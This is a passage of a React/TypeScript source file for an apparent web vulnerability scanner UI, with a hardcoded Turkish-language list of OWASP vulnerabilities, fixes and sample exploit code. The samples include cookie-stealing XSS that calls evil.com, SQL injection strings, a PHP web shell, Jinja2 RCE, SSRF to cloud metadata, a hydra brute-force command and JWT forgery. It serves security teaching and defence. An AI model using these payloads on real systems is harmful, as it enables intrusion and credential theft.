import { useState, useEffect, useCallback, useRef } from 'react';
import { motion, AnimatePresence } from 'framer-motion';
import {
  Shield, ShieldAlert, ShieldCheck, Search, AlertTriangle,
  Bug, Lock, Globe, Server, Database, Code, Terminal,
  ChevronDown, ChevronUp, Zap, Eye, Skull, Wifi,
  FileWarning, Unlock, Crosshair, Activity, Download,
  Network, Cpu, HardDrive, Layers, Radio, Fingerprint,
  Key, FileText, Settings, Wifi as WifiIcon, ShieldOff,
  AlertCircle, Info, CheckCircle, XCircle, Clock,
  TrendingUp, BarChart3, PieChart, Map, Target
} from 'lucide-react';

// Types
interface Vulnerability {
  id: string;
  name: string;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  category: string;
  owaspCategory: string;
  location: string;
  description: string;
  impact: string;
  exploitScenario: string;
  exploitCode?: string;
  recommendation: string;
  cvss: number;
  cwe: string;
  references: string[];
}

interface PortResult {
  port: number;
  service: string;
  version: string;
  state: string;
  risk: string;
}

interface DNSRecord {
  type: string;
  name: string;
  value: string;
  ttl: string;
}

interface TechnologyStack {
  category: string;
  technology: string;
  version: string;
  vulnerabilities: number;
}

interface ScanResult {
  url: string;
  scanTime: string;
  scanDuration: string;
  scanMode: string;
  totalVulnerabilities: number;
  critical: number;
  high: number;
  medium: number;
  low: number;
  info: number;
  riskScore: number;
  vulnerabilities: Vulnerability[];
  ports: PortResult[];
  dns: DNSRecord[];
  technologies: TechnologyStack[];
  serverInfo: {
    server: string;
    technology: string;
    ssl: string;
    sslGrade: string;
    headers: string[];
    ip: string;
    country: string;
    asn: string;
  };
  networkMap: {
    nodes: { id: string; label: string; type: string }[];
    connections: { from: string; to: string; protocol: string }[];
  };
}

// Comprehensive vulnerability database
const vulnerabilityDatabase: Omit<Vulnerability, 'id'>[] = [
  {
    name: "SQL Injection (SQLi) - Union Based",
    severity: "critical",
    category: "Injection",
    owaspCategory: "A03:2021 - Injection",
    location: "/api/users?id= parametresi",
    description: "Kullanıcı girdileri prepared statement kullanılmadan doğrudan SQL sorgularına ekleniyor. Union-based SQL injection ile veritabanındaki tüm tablolara erişim sağlanabilir.",
    impact: "Tüm veritabanındaki verilerin çalınması, kullanıcı şifrelerinin ve kişisel bilgilerin ele geçirilmesi, verilerin silinmesi veya değiştirilmesi, admin hesaplarına erişim.",
    exploitScenario: "Saldırgan, login formuna ' UNION SELECT username,password FROM users-- yazarak tüm kullanıcı bilgilerini çalabilir. GROUP_CONCAT ile tüm tablo isimlerini öğrenebilir.",
    exploitCode: "GET /api/users?id=1' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables-- HTTP/1.1\nHost: target.com\n\n-- Response: Tüm veritabanı tabloları listelenir",
    recommendation: "Prepared statements (parametreli sorgular) kullanılmalı. ORM kütüphaneleri tercih edilmeli. Input validation ve WAF uygulanmalı. Least privilege prensibi ile DB kullanıcıları oluşturulmalı.",
    cvss: 9.8,
    cwe: "CWE-89",
    references: ["https://owasp.org/www-community/attacks/SQL_Injection", "https://cwe.mitre.org/data/definitions/89.html"]
  },
  {
    name: "SQL Injection - Blind/Time-Based",
    severity: "critical",
    category: "Injection",
    owaspCategory: "A03:2021 - Injection",
    location: "/api/products?category= parametresi",
    description: "Hata mesajları gizlense bile, zaman tabanlı SQL injection ile veritabanından bilgi çıkarılabilir. SLEEP() veya BENCHMARK() fonksiyonları kullanılır.",
    impact: "Veritabanından karakter karakter bilgi çıkarımı. Şifre hash'lerinin brute-force ile çözülmesi. Admin credentials ele geçirilmesi.",
    exploitScenario: "Saldırgan, IF(SUBSTRING(password,1,1)='a', SLEEP(5), 0) sorgusu ile her karakteri test ederek admin şifresini karakter karakter çıkarabilir.",
    exploitCode: "GET /api/products?category=1' AND IF(SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a',SLEEP(5),0)-- HTTP/1.1\nHost: target.com\n\n-- 5 saniye gecikme = karakter doğru",
    recommendation: "Prepared statements kullanılmalı. WAF kuralları time-based SQLi pattern'lerini engellemeli. Database response time'ları izlenmeli.",
    cvss: 9.5,
    cwe: "CWE-89",
    references: ["https://owasp.org/www-community/attacks/Blind_SQL_Injection"]
  },
  {
    name: "Reflected Cross-Site Scripting (XSS)",
    severity: "high",
    category: "Injection",
    owaspCategory: "A03:2021 - Injection",
    location: "/search?q= parametresi",
    description: "Kullanıcı girdileri HTML çıktısına encode edilmeden yansıtılıyor. Saldırganlar zararlı JavaScript kodlarını URL üzerinden enjekte edebilir.",
    impact: "Kullanıcı cookie'lerinin çalınması, kullanıcı adına işlemler yapma, phishing saldırıları, keylogger yerleştirme, kripto madencilik scriptleri.",
    exploitScenario: "Saldırgan, kurban'a özel hazırlanmış URL gönderir: site.com/search?q=<script>fetch('http://evil.com/steal?c='+document.cookie)</script>",
    exploitCode: "GET /search?q=<script>new Image().src='http://evil.com/steal?c='+document.cookie</script> HTTP/1.1\nHost: target.com\n\n-- Kullanıcı bu URL'yi tıkladığında cookie'leri saldırgana gönderilir",
    recommendation: "Tüm çıktılar HTML entity encode edilmeli. Content-Security-Policy header'ı kullanılmalı. HttpOnly ve Secure cookie flag'ları aktif edilmeli. Output encoding kütüphaneleri kullanılmalı.",
    cvss: 8.1,
    cwe: "CWE-79",
    references: ["https://owasp.org/www-community/attacks/xss/"]
  },
  {
    name: "Stored Cross-Site Scripting (XSS)",
    severity: "critical",
    category: "Injection",
    owaspCategory: "A03:2021 - Injection",
    location: "/comments ve /profile/bio alanları",
    description: "Kullanıcı girdileri veritabanına kaydedilip daha sonra tüm kullanıcılara gösterilirken encode edilmiyor. Kalıcı XSS olarak da bilinir.",
    impact: "Siteyi ziyaret eden TÜM kullanıcıların etkilenmesi. Mass account compromise. Worm benzeri yayılma. Admin session'larının çalınması.",
    exploitScenario: "Saldırgan yorum formuna <img src=x onerror='fetch(\"http://evil.com/\"+document.cookie)'> yazar. Bu yorumu gören herkesin session'ı çalınır.",
    exploitCode: "POST /comments HTTP/1.1\nContent-Type: application/json\n\n{\"comment\":\"<img src=x onerror=\\\"fetch('http://evil.com/'+document.cookie)\\\">Nice post!\"}\n\n-- Bu yorumu gören herkes etkilenir",
    recommendation: "Input sanitization ve output encoding birlikte uygulanmalı. DOMPurify gibi kütüphaneler kullanılmalı. CSP ile inline script'ler engellenmeli. Kullanıcı HTML'leri sanitize edilmeli.",
    cvss: 9.1,
    cwe: "CWE-79",
    references: ["https://owasp.org/www-community/attacks/xss/"]
  },
  {
    name: "Broken Authentication - No Rate Limiting",
    severity: "critical",
    category: "Authentication",
    owaspCategory: "A07:2021 - Identification and Authentication Failures",
    location: "/login ve /api/auth/reset-password",
    description: "Login ve şifre sıfırlama endpoint'lerinde rate limiting uygulanmamış. Sınırsız deneme hakkı brute-force saldırılarına olanak tanır.",
    impact: "Zayıf şifrelerin kolayca kırılması. Admin hesaplarının ele geçirilmesi. Account lockout DoS saldırıları.",
    exploitScenario: "Saldırgan hydra ile saniyede 1000 şifre denemesi yapabilir. 10 dakika içinde 600.000 farklı şifre denenir.",
    exploitCode: "$ hydra -l admin -P rockyou.txt target.com http-post-form '/login:user=^USER^&pass=^PASS^:Invalid'\n\n-- [STATUS] 1000+ attempts/minute, no lockout detected",
    recommendation: "Rate limiting (5 deneme/1 dakika) uygulanmalı. CAPTCHA eklenmeli. Progressive delay implement edilmeli. Account lockout politikası oluşturulmalı. MFA zorunlu kılınmalı.",
    cvss: 9.1,
    cwe: "CWE-307",
    references: ["https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/04-Review_Old_Backup_and_Unreferenced_Files_for_Sensitive_Information"]
  },
  {
    name: "Weak Session Management",
    severity: "high",
    category: "Session Management",
    owaspCategory: "A07:2021 - Identification and Authentication Failures",
    location: "Set-Cookie Headers ve Session Token üretimi",
    description: "Session token'ları tahmin edilebilir şekilde üretiliyor veya güvenli iletilmiyor. Session fixation ve hijacking saldırılarına açık.",
    impact: "Oturum ele geçirilmesi, kullanıcıların hesaplarına yetkisiz erişim, session fixation ile önceden bilinen session ile giriş.",
    exploitScenario: "Saldırgan, ?session_id=abc123 parametresi ile kendi session'ını kurban'a fix eder. Kurban login olduğunda saldırgan aynı session ile erişim sağlar.",
    exploitCode: "// Session token prediction\nconst tokens = [];\nfor(let i=0; i<100; i++) {\n  tokens.push(generateSession()); // Sequential pattern detected\n}\n// Next token: SESS_000101 (predictable!)",
    recommendation: "Session token'ları kriptografik olarak güvenli üretilmeli (256-bit random). Secure, HttpOnly, SameSite=Strict flag'ları kullanılmalı. Session regeneration login sonrası yapılmalı.",
    cvss: 8.3,
    cwe: "CWE-384",
    references: ["https://owasp.org/www-community/attacks/Session_fixation"]
  },
  {
    name: "Cross-Site Request Forgery (CSRF)",
    severity: "medium",
    category: "Session Management",
    owaspCategory: "A01:2021 - Broken Access Control",
    location: "/api/settings/update ve /api/transfer",
    description: "State-değiştiren isteklerde CSRF token kontrolü yapılmıyor. Saldırganlar kullanıcıları farkında olmadan istek yapmaya zorlayabilir.",
    impact: "Kullanıcı adına yetkisiz işlemler yapma, para transferi, email/password değiştirme, yetki yükseltme.",
    exploitScenario: "Saldırgan, kullanıcıya özel HTML sayfası gönderir. Sayfa arka planda kullanıcının session'ı ile para transferi formunu submit eder.",
    exploitCode: "<html>\n<body onload=\"document.forms[0].submit()\">\n<form method=\"POST\" action=\"https://target.com/api/transfer\">\n<input type=\"hidden\" name=\"to\" value=\"attacker_account\">\n<input type=\"hidden\" name=\"amount\" value=\"10000\">\n</form>\n</body>\n</html>",
    recommendation: "CSRF token'ları tüm state-changing isteklere eklenmeli. SameSite=Strict cookie attribute'u kullanılmalı. Double-submit cookie pattern uygulanmalı. Origin/Referer header doğrulaması yapılmalı.",
    cvss: 7.5,
    cwe: "CWE-352",
    references: ["https://owasp.org/www-community/attacks/csrf"]
  },
  {
    name: "Insecure Direct Object Reference (IDOR)",
    severity: "high",
    category: "Access Control",
    owaspCategory: "A01:2021 - Broken Access Control",
    location: "/api/documents/{id} ve /api/invoices/{id}",
    description: "Nesnelere doğrudan referanslarda yetkilendirme kontrolü yapılmıyor. Sequential ID'ler ile tüm kaynaklara erişim mümkün.",
    impact: "Diğer kullanıcıların özel verilerine erişim, faturaların indirilmesi, kişisel bilgilerin çalınması, veri sızıntısı.",
    exploitScenario: "Saldırgan /api/invoices/1001, /api/invoices/1002... şeklinde ID'leri brute-force ederek tüm kullanıcıların faturalarını indirebilir.",
    exploitCode: "for id in range(1000, 9999):\n  response = requests.get(f'https://target.com/api/invoices/{id}', \n    cookies={'session': victim_session})\n  if response.status_code == 200:\n    save_invoice(id, response.content)",
    recommendation: "Her istekte yetkilendirme kontrolü yapılmalı. Sequential ID'ler yerine UUID kullanılmalı. Object-level authorization middleware implement edilmeli. Access control matrix oluşturulmalı.",
    cvss: 7.8,
    cwe: "CWE-639",
    references: ["https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/04-Testing_for_Insecure_Direct_Object_References"]
  },
  {
    name: "Server-Side Request Forgery (SSRF)",
    severity: "critical",
    category: "Injection",
    owaspCategory: "A10:2021 - Server-Side Request Forgery",
    location: "/api/fetch?url= ve /api/webhook/callback",
    description: "Sunucu tarafında yapılan HTTP isteklerinde URL doğrulaması yetersiz. Saldırgan sunucuyu iç ağ kaynaklarına istek yapmaya zorlayabilir.",
    impact: "Cloud metadata'dan credential çalma (AWS/GCP/Azure), iç ağ servislerinin keşfi, internal API'lere erişim, dosya sistemi okuma (file://).",
    exploitScenario: "Saldırgan /api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ ile AWS IAM role credentials'ları çalarak tam cloud erişimi elde eder.",
    exploitCode: "GET /api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/admin-role HTTP/1.1\nHost: target.com\n\n-- Response: AWS Access Key, Secret Key, Session Token",
    recommendation: "URL whitelist kullanılmalı. Internal IP aralıkları (10.x, 172.16-31.x, 192.168.x, 169.254.x) engellenmeli. DNS rebinding koruması eklenmeli. Cloud metadata endpoint'lerine network-level erişim kısıtlanmalı.",
    cvss: 9.2,
    cwe: "CWE-918",
    references: ["https://owasp.org/www-community/attacks/Server_Side_Request_Forgery"]
  },
  {
    name: "XML External Entity (XXE) Injection",
    severity: "high",
    category: "Injection",
    owaspCategory: "A05:2021 - Security Misconfiguration",
    location: "/api/import/xml ve /api/soap/endpoint",
    description: "XML parser external entity'leri process ediyor. Saldırgan sunucudan dosya okuyabilir, SSRF yapabilir veya DoS oluşturabilir.",
    impact: "Sunucudaki hassas dosyaların okunması (/etc/passwd, .env, config dosyaları), iç ağ taraması, billion laughs DoS saldırısı.",
    exploitScenario: "Saldırgan XML import'a <!ENTITY xxe SYSTEM 'file:///etc/passwd'> ekleyerek sunucunun kullanıcı listesini çalar.",
    exploitCode: "<?xml version=\"1.0\"?>\n<!DOCTYPE foo [\n<!ENTITY xxe SYSTEM \"file:///etc/passwd\">\n]>\n<data>&xxe;</data>\n\n-- Response: root:x:0:0:root:/root:/bin/bash...",
    recommendation: "XML parser'da DTD ve external entity'ler devre dışı bırakılmalı. JSON gibi daha güvenli formatlar tercih edilmeli. Input validation uygulanmalı. XML bomb koruması eklenmeli.",
    cvss: 7.5,
    cwe: "CWE-611",
    references: ["https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing"]
  },
  {
    name: "Remote Code Execution (RCE) via File Upload",
    severity: "critical",
    category: "File Upload",
    owaspCategory: "A03:2021 - Injection",
    location: "/api/upload/avatar ve /api/documents/upload",
    description: "Dosya yükleme endpoint'inde dosya tipi ve içeriği doğrulanmıyor. Saldırgan web shell yükleyerek sunucu üzerinde komut çalıştırabilir.",
    impact: "Sunucunun tam kontrolü, lateral movement, veri çalma, ransomware, botnet'e katılma, diğer sunuculara saldırı.",
    exploitScenario: "Saldırgan, avatar upload formuna .php uzantılı web shell yükler. Shell üzerinden sistem komutları çalıştırır, veritabanına erişir, diğer sunuculara saldırır.",
    exploitCode: "<?php system($_GET['cmd']); ?>\n-- Upload as: avatar.php.jpg (double extension bypass)\n-- Access: /uploads/avatar.php.jpg?cmd=cat /etc/passwd",
    recommendation: "Dosya tipleri MIME type ve magic bytes ile doğrulanmalı. Beyaz liste (whitelist) kullanılmalı. Yüklenen dosyalar farklı domain/subdomain'de serve edilmeli. Dosya isimleri randomize edilmeli.",
    cvss: 9.8,
    cwe: "CWE-434",
    references: ["https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload"]
  },
  {
    name: "Path Traversal / Directory Traversal",
    severity: "high",
    category: "File Access",
    owaspCategory: "A01:2021 - Broken Access Control",
    location: "/download?file= ve /static/images/ endpoint'leri",
    description: "Dosya yolu parametreleri yeterli şekilde doğrulanmıyor. ../ sekansları ile sunucu dosya sisteminde gezinme mümkün.",
    impact: "Sistem dosyalarının okunması, yapılandırma dosyalarının ele geçirilmesi, kaynak kodunun çalınması, credential'ların elde edilmesi.",
    exploitScenario: "Saldırgan /download?file=....//....//....//etc/passwd yazarak sunucunun şifre dosyasını okuyabilir. .env dosyasından API key'leri çalabilir.",
    exploitCode: "GET /download?file=../../../.env HTTP/1.1\nHost: target.com\n\n-- Response: DB_PASSWORD=supersecret123\n-- API_KEY=sk_live_xxxxx\n-- AWS_SECRET=AKIA...",
    recommendation: "Dosya yolları whitelist ile doğrulanmalı. Path traversal karakterleri (..) filtrelenmeli. Chroot jail veya container izolasyonu kullanılmalı. Canonical path kontrolü yapılmalı.",
    cvss: 7.5,
    cwe: "CWE-22",
    references: ["https://owasp.org/www-community/attacks/Path_Traversal"]
  },
  {
    name: "Missing Security Headers",
    severity: "medium",
    category: "Configuration",
    owaspCategory: "A05:2021 - Security Misconfiguration",
    location: "HTTP Response Headers",
    description: "Kritik güvenlik header'ları eksik: Content-Security-Policy, Strict-Transport-Security, X-Content-Type-Options, X-Frame-Options, Permissions-Policy.",
    impact: "Clickjacking, MIME-sniffing, XSS, downgrade saldırıları, veri sızıntısı via iframe.",
    exploitScenario: "Saldırgan siteyi iframe içinde gösterip transparent butonlarla kullanıcıyı kandırır (clickjacking). MIME-sniffing ile zararlı dosya çalıştırır.",
    exploitCode: "Missing Headers Detected:\n✗ Content-Security-Policy\n✗ Strict-Transport-Security\n✗ X-Content-Type-Options\n✗ X-Frame-Options\n✗ Permissions-Policy\n✗ Referrer-Policy",
    recommendation: "Content-Security-Policy: default-src 'self'; script-src 'self'\nStrict-Transport-Security: max-age=31536000; includeSubDomains\nX-Content-Type-Options: nosniff\nX-Frame-Options: DENY\nReferrer-Policy: strict-origin-when-cross-origin",
    cvss: 6.1,
    cwe: "CWE-693",
    references: ["https://owasp.org/www-project-secure-headers/"]
  },
  {
    name: "Insecure Deserialization",
    severity: "critical",
    category: "Serialization",
    owaspCategory: "A08:2021 - Software and Data Integrity Failures",
    location: "/api/session ve cookie değerleri",
    description: "Güvenilmeyen veriler deserialize ediliyor. Saldırgan serialized objeleri manipüle ederek uzaktan kod çalıştırabilir.",
    impact: "Remote Code Execution (RCE), privilege escalation, uygulama mantığının bypass edilmesi, DoS.",
    exploitScenario: "Saldırgan PHP session cookie'sini manipüle ederek serialized payload gönderir. unserialize() fonksiyonu tetiklendiğinde sunucuda komut çalışır.",
    exploitCode: "Cookie: session=O:8:\"stdClass\":1:{s:4:\"cmd\";s:21:\"cat /etc/shadow\";}\n\n-- PHP deserialize chain:\nO:4:\"User\":2:{s:4:\"name\";s:5:\"admin\";s:5:\"admin\";b:1;}",
    recommendation: "Güvenilmeyen veriler deserialize edilmemeli. JSON gibi integrity-check yapılabilen formatlar kullanılmalı. Signed cookies kullanılmalı. Type checking implement edilmeli.",
    cvss: 9.8,
    cwe: "CWE-502",
    references: ["https://owasp.org/www-community/vulnerabilities/Deserialization_of_untrusted_data"]
  },
  {
    name: "Sensitive Data Exposure in API Response",
    severity: "high",
    category: "Data Protection",
    owaspCategory: "A02:2021 - Cryptographic Failures",
    location: "/api/users/{id} ve /api/admin/export",
    description: "API yanıtları gereğinden fazla veri döndürüyor. Password hash, internal ID, PII gibi hassas veriler client'a gönderiliyor.",
    impact: "Veri sızıntısı, PII ifşası, password hash'lerinin offline crack edilmesi, privacy ihlali (GDPR/KVKK).",
    exploitScenario: "Saldırgan /api/users/1 endpoint'ini çağırarak kullanıcı şifre hash'ini, TC kimlik numarasını ve tüm kişisel bilgilerini elde eder.",
    exploitCode: "GET /api/users/1 HTTP/1.1\n\nResponse:\n{\n  \"id\": 1,\n  \"name\": \"Ahmet Yılmaz\",\n  \"email\": \"ahmet@mail.com\",\n  \"password_hash\": \"$2b$10$xxxxx\",  // EXPOSED!\n  \"tc_no\": \"12345678901\",  // EXPOSED!\n  \"internal_notes\": \"VIP customer\"  // EXPOSED!\n}",
    recommendation: "API response'ları sadece gerekli alanları içermeli (DTO pattern). Hassas alanlar asla client'a gönderilmemeli. Data masking uygulanmalı. API schema validation kullanılmalı.",
    cvss: 7.5,
    cwe: "CWE-200",
    references: ["https://owasp.org/API-Security/editions/2023/en/0xa3-excessive-data-exposure/"]
  },
  {
    name: "JWT Token Vulnerabilities",
    severity: "high",
    category: "Authentication",
    owaspCategory: "A07:2021 - Identification and Authentication Failures",
    location: "Authorization: Bearer <token> header",
    description: "JWT implementasyonunda kritik hatalar: 'none' algorithm kabul ediliyor, secret key zayıf, token expiration kontrolü yok.",
    impact: "Token forgery ile herhangi bir kullanıcı olarak giriş, admin yetkisi kazanma, süresiz oturum.",
    exploitScenario: "Saldırgan JWT algorithm'ını 'none' olarak değiştirerek imzasız token üretir. Sunucu bu token'ı geçerli kabul eder.",
    exploitCode: "// JWT 'none' algorithm attack\nconst header = {\"alg\":\"none\",\"typ\":\"JWT\"};\nconst payload = {\"sub\":\"admin\",\"role\":\"superadmin\",\"iat\":9999999999};\nconst token = btoa(JSON.stringify(header))+'.'+btoa(JSON.stringify(payload))+'.';\n\n// Weak secret brute force\n// Secret found: \"secret123\" (cracked in 2 seconds)",
    recommendation: "RS256 veya ES256 gibi asymmetric algoritmalar kullanılmalı. 'none' algorithm reddedilmeli. Secret key en az 256-bit olmalı. Token expiration zorunlu olmalı. Token rotation implement edilmeli.",
    cvss: 8.6,
    cwe: "CWE-345",
    references: ["https://owasp.org/www-community/vulnerabilities/JSON_Web_Token_Cheat_Sheet"]
  },
  {
    name: "CORS Misconfiguration",
    severity: "medium",
    category: "Configuration",
    owaspCategory: "A05:2021 - Security Misconfiguration",
    location: "Access-Control-Allow-Origin Header",
    description: "CORS politikası çok geniş yapılandırılmış. Access-Control-Allow-Origin: * veya dinamik olarak herhangi bir origin'e izin veriyor.",
    impact: "Cross-origin veri çalma, authenticated API endpoint'lerine yetkisiz erişim, CSRF benzeri saldırılar.",
    exploitScenario: "Saldırgan kendi sitesinden (evil.com) target.com API'sine credentialed istek atarak kullanıcı verilerini çalar.",
    exploitCode: "// Attacker's site: evil.com\nfetch('https://target.com/api/user/profile', {\n  credentials: 'include'\n}).then(r => r.json()).then(data => {\n  // All user data stolen!\n  sendToAttacker(data);\n});\n\n// Server responds with:\n// Access-Control-Allow-Origin: https://evil.com (BAD!)\n// Access-Control-Allow-Credentials: true",
    recommendation: "CORS whitelist sadece güvenilir domain'leri içermeli. Wildcard (*) kullanılmamalı. Origin doğrulaması server-side yapılmalı. Sadece gerekli HTTP metodlarına izin verilmeli.",
    cvss: 6.5,
    cwe: "CWE-942",
    references: ["https://owasp.org/www-community/attacks/CORS_OriginHeaderScrutiny"]
  },
  {
    name: "Server-Side Template Injection (SSTI)",
    severity: "critical",
    category: "Injection",
    owaspCategory: "A03:2021 - Injection",
    location: "/email/preview?template= ve /cms/render",
    description: "Kullanıcı girdileri server-side template engine'e doğrudan enjekte ediliyor. Saldırgan sunucu tarafında kod çalıştırabilir.",
    impact: "Remote Code Execution, sunucunun tam kontrolü, dosya sistemi erişimi, environment variable'ların çalınması.",
    exploitScenario: "Saldırgan {{7*7}} göndererek template injection'ı test eder. Sonra {{config.__class__.__mro__[1].__subclasses__()}} ile tüm Python sınıflarına erişir.",
    exploitCode: "GET /email/preview?template={{config.__class__.__init__.__globals__['os'].popen('id').read()}} HTTP/1.1\n\n-- Jinja2 RCE:\n-- {{''.__class__.__mro__[1].__subclasses__()[407]('cat /etc/passwd',shell=True,stdout=-1).communicate()[0]}}",
    recommendation: "Kullanıcı girdileri template'lere doğrudan enjekte edilmemeli. Sandbox mode kullanılmalı. Jinja2'de autoescape aktif edilmeli. Kullanıcı template'leri restricted environment'de çalıştırılmalı.",
    cvss: 9.8,
    cwe: "CWE-1336",
    references: ["https://owasp.org/www-community/attacks/Server_Side_Template_Injection"]
  },
  {
    name: "Open Redirect",
    severity: "low",
    category: "Validation",
    owaspCategory: "A01:2021 - Broken Access Control",
    location: "/redirect?url= ve /logout?returnUrl=",
    description: "Yönlendirme parametreleri doğrulanmadan kullanılıyor. Saldırgan kullanıcıları zararlı sitelere yönlendirebilir.",
    impact: "Phishing saldırılarında güvenilir domain kullanımı, OAuth token çalma, credential harvesting.",
    exploitScenario: "Saldırgan: https://bank.com/redirect?url=http://fake-bank.com gönderir. Kullanıcı güvenilir domain'i gördüğü için tuzağa düşer.",
    exploitCode: "GET /redirect?url=http://evil.com/phishing HTTP/1.1\nHost: trusted-bank.com\n\n-- 302 Redirect to: http://evil.com/phishing\n-- User sees trusted domain in initial URL",
    recommendation: "Redirect URL'leri whitelist ile doğrulanmalı. Relative path'ler kullanılmalı. Kullanıcıya yönlendirme hakkında uyarı gösterilmeli. URL encoding bypass'ları filtrelenmeli.",
    cvss: 4.7,
    cwe: "CWE-601",
    references: ["https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html"]
  },
  {
    name: "Insecure Cookie Configuration",
    severity: "medium",
    category: "Session Management",
    owaspCategory: "A07:2021 - Identification and Authentication Failures",
    location: "Set-Cookie Response Headers",
    description: "Cookie'ler Secure, HttpOnly ve SameSite flag'leri olmadan ayarlanmış. Session cookie'leri JavaScript ile erişilebilir.",
    impact: "XSS ile cookie çalma, MITM saldırılarında session hijacking, CSRF saldırılarına açık olma.",
    exploitScenario: "XSS açığı bulan saldırgan document.cookie ile session token'ı çalar. HTTP üzerinden MITM ile cookie'ler ağ dinlenerek ele geçirilir.",
    exploitCode: "// Current cookie (INSECURE):\nSet-Cookie: session=abc123; Path=/\n\n// Should be:\nSet-Cookie: session=abc123; Path=/; Secure; HttpOnly; SameSite=Strict\n\n// XSS attack:\n<script>fetch('http://evil.com/'+document.cookie)</script>",
    recommendation: "Tüm cookie'ler Secure; HttpOnly; SameSite=Strict flag'leri ile ayarlanmalı. Session cookie'leri kısa ömürlü olmalı. Cookie prefix'leri kullanılmalı (__Host-, __Secure-).",
    cvss: 5.9,
    cwe: "CWE-614",
    references: ["https://owasp.org/www-community/controls/SecureCookieAttribute"]
  },
  {
    name: "Information Disclosure via Error Messages",
    severity: "low",
    category: "Error Handling",
    owaspCategory: "A05:2021 - Security Misconfiguration",
    location: "Tüm API endpoint'leri (500 errors)",
    description: "Hata mesajları stack trace, veritabanı bilgileri, dosya yolları ve sunucu detaylarını ifşa ediyor.",
    impact: "Saldırganlar sistem mimarisi hakkında bilgi toplayarak daha hedefli saldırılar planlayabilir. Internal path'ler, DB isimleri, framework versiyonları ifşa olur.",
    exploitScenario: "Saldırgan özel hazırlanmış girdilerle hata tetikleyerek: veritabanı yapısını, kullanılan framework versiyonunu, sunucu dosya yolunu ve internal IP'leri öğrenir.",
    exploitCode: "GET /api/users?id=' HTTP/1.1\n\nResponse (500):\nMySQL Error: You have an error in your SQL syntax...\n/usr/share/nginx/html/app/models/User.php on line 42\nStack trace: #0 /var/www/app/db.php(15)...\nServer: internal-db-01 (10.0.1.5)",
    recommendation: "Production'da detaylı hata mesajları kapatılmalı (display_errors=Off). Generic hata sayfaları kullanılmalı. Hatalar merkezi log sistemine yazılmalı. Error monitoring (Sentry, Bugsnag) kullanılmalı.",
    cvss: 4.3,
    cwe: "CWE-209",
    references: ["https://owasp.org/www-community/attacks/Improper_Error_Handling"]
  },
  {
    name: "Subdomain Takeover",
    severity: "high",
    category: "DNS/Infrastructure",
    owaspCategory: "A05:2021 - Security Misconfiguration",
    location: "DNS CNAME records - api.target.com, dev.target.com",
    description: "Aktif olmayan servislerin CNAME kayıtları temizlenmemiş. Saldırgan bu servisleri register ederek subdomain kontrolünü ele geçirebilir.",
    impact: "Subdomain üzerinde tam kontrol, phishing, cookie çalma (parent domain), SSL sertifika issuance, email spoofing.",
    exploitScenario: "Saldırgan, kullanılmayan GitHub Pages CNAME'ini tespit eder ve aynı isimle GitHub'da repo oluşturur. dev.target.com artık saldırganın kontrolünde.",
    exploitCode: "$ dig CNAME dev.target.com\ndev.target.com. CNAME old-service.herokuapp.com.\n\n$ curl -I https://old-service.herokuapp.com\nHTTP/2 404 (no such app)\n\n// Attacker creates 'old-service' on Heroku → takeover complete",
    recommendation: "DNS kayıtları düzenli olarak audit edilmeli. Kullanılmayan CNAME'ler kaldırılmalı. Subdomain monitoring araçları kullanılmalı. Dangling DNS detection implement edilmeli.",
    cvss: 7.8,
    cwe: "CWE-350",
    references: ["https://hackerone.com/reports/737169"]
  },
  {
    name: "API Rate Limiting Bypass",
    severity: "medium",
    category: "API Security",
    owaspCategory: "A04:2021 - Insecure Design",
    location: "/api/* endpoints",
    description: "Rate limiting sadece IP bazlı uygulanmış ve X-Forwarded-For header'ı ile bypass edilebiliyor. Alternatif olarak endpoint variation ile de atlanabilir.",
    impact: "Brute-force saldırıları, API abuse, DoS, credential stuffing, scraping.",
    exploitScenario: "Saldırgan her istekte farklı X-Forwarded-For header'ı göndererek rate limit'i bypass eder. Veya /api/v1/users ve /api/v2/users farklı sayılır.",
    exploitCode: "GET /api/login HTTP/1.1\nX-Forwarded-For: 1.1.1.1\n\nGET /api/login HTTP/1.1\nX-Forwarded-For: 2.2.2.2\n\n// Each request appears from different IP\n// Rate limit never triggered",
    recommendation: "Rate limiting sadece client-side IP'ye değil, user ID ve API key'e göre de uygulanmalı. X-Forwarded-For trust edilmemeli. Sliding window algorithm kullanılmalı. Distributed rate limiting implement edilmeli.",
    cvss: 6.5,
    cwe: "CWE-770",
    references: ["https://owasp.org/API-Security/editions/2023/en/0xa4-lack-of-resources-and-rate-limiting/"]
  },
  {
    name: "Mass Assignment / Auto-Binding",
    severity: "high",
    category: "API Security",
    owaspCategory: "A08:2021 - Software and Data Integrity Failures",
    location: "/api/users/update ve /api/profile/edit",
    description: "API endpoint'leri kullanıcı kontrolündeki tüm parametreleri modele bağlıyor. Saldırgan yetki seviyesi, bakiye gibi hassas alanları değiştirebilir.",
    impact: "Privilege escalation, hesap bakiyesi değiştirme, admin yetkisi kazanma, veri manipülasyonu.",
    exploitScenario: "Saldırgan profile update isteğine {\"role\": \"admin\", \"balance\": 999999} ekleyerek kendi hesabını admin yapar ve bakiyesini değiştirir.",
    exploitCode: "PUT /api/users/update HTTP/1.1\nContent-Type: application/json\n\n{\n  \"name\": \"Attacker\",\n  \"email\": \"attacker@mail.com\",\n  \"role\": \"admin\",        // ADDED!\n  \"is_verified\": true,    // ADDED!\n  \"balance\": 999999       // ADDED!\n}\n\n// Response: 200 OK (all fields updated)",
    recommendation: "Whitelist-based field binding kullanılmalı. Sadece güncellenebilir alanlar tanımlanmalı. DTO (Data Transfer Object) pattern uygulanmalı. Sensitive fields API input'tan exclude edilmeli.",
    cvss: 8.0,
    cwe: "CWE-915",
    references: ["https://owasp.org/www-community/vulnerabilities/Mass_Assignment_Cheat_Sheet"]
  },
  {
    name: "Weak Cryptography / Hashing",
    severity: "high",
    category: "Cryptography",
